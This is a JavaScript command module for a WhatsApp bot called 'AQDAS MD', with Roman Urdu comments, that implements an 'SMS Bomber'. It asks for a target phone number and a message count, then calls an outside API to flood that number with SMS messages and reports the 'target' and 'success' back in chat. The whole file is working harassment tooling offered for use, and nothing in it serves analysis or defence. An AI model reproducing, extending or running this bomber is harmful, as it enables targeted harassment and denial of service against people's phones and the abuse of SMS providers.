// ═══════════════════════════════════════════════════════════════════
//  AQDAS MD — SMS Bomber Command (.num)
//  API: https://api.ramzan-ahsan.workers.dev/api/sms
// ═══════════════════════════════════════════════════════════════════

import fs from 'fs';
import path from 'path';
import { fileURLToPath } from 'url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

// Har user ke step (state) yaad rakhne ke liye
const states = new Map();
const hookedSocks = new WeakSet();

function ensureHook(ctx) {
    const sock = ctx.sock;
    if (!sock || hookedSocks.has(sock)) return;
    hookedSocks.add(sock);

    sock.ev.on('messages.upsert', async ({ messages, type }) => {
        if (type !== 'notify' && type !== 'append') return;

        for (const msg of messages) {
            try {
                if (!msg?.message || !msg.key?.remoteJid) continue;
                if (!msg.key.fromMe) continue; // Sirf aapke messages process honge
                
                const jid = msg.key.remoteJid;
                const state = states.get(jid);
                if (!state) continue;

                const text = msg.message.conversation || msg.message.extendedTextMessage?.text || '';
                // Agar command hai ya khali hai toh skip karo
                if (!text || /^[./!#]/.test(text.trim())) continue; 

                const reply = (t) => sock.sendMessage(jid, { text: t }).catch(() => {});

                // ✅ Step 2: Count Process Karna
                if (state.step === 'await_count') {
                    const count = parseInt(text.trim());
                    if (isNaN(count) || count <= 0) {
                        await reply('⚠️ *Galat Count!* Sirf number likhein (Example: 50)');
                        continue;
                    }
                    
                    states.delete(jid); // State clear karein

                    // 🚀 Boom Real Started Message
                    const stylishStart = `╭━━━〔 🚀 *BOOM REAL STARTED* 〕━━━╮\n` +
                                         `┃ 🎯 *Target* : ${state.phone}\n` +
                                         `┃ 🔢 *Count*  : ${count}\n` +
                                         `┃ ⚡ *Status* : Processing...\n` +
                                         `╰━━━━━━━━━━━━━━━━━━━━━━━━╯`;
                    await reply(stylishStart);

                    // API Call
                    try {
                        const url = `https://api.ramzan-ahsan.workers.dev/api/sms?phone=${encodeURIComponent(state.phone)}&count=${count}`;
                        const res = await fetch(url);
                        const data = await res.json().catch(() => ({}));

                        // ✅ Success Message
                        const stylishSuccess = `╭━━━〔 ✅ *SUCCESS* 〕━━━╮\n` +
                                               `┃ 🎯 *Target* : ${state.phone}\n` +
                                               `┃ 🔢 *Count*  : ${count}\n` +
                                               `┃ 🟢 *Result* : ${data.message || 'SMS Sent successfully'}\n` +
                                               `╰━━━━━━━━━━━━━━━━━━━╯`;
                        await reply(stylishSuccess);

                    } catch (err) {
                        await reply(`❌ *API Error:* ${err.message}`);
                    }
                }
            } catch (e) {
                console.error('[NumBomb Hook Error]:', e.message);
            }
        }
    });
}

export default {
    name: 'num',
    alias: ['numbomb', 'smsbomb'],
    category: 'tools',
    async run(ctx) {
        ensureHook(ctx);
        
        // Phone number nikalein
        const text = ctx.text || '';
        const phone = text.trim().split(' ')[0]; 

        if (!phone || phone.length < 8) {
            return ctx.reply('📝 *Usage:* .num <phone_number>\nExample: .num 923001234567');
        }

        // State set karein ke count ka wait kar raha hai
        states.set(ctx.jid, { phone, step: 'await_count' });

        // Step 1: Count Maange
        return ctx.reply(`🎯 *Target:* ${phone}\n\n🔢 *Max Count likhein* (Example: 50):`);
    }
};
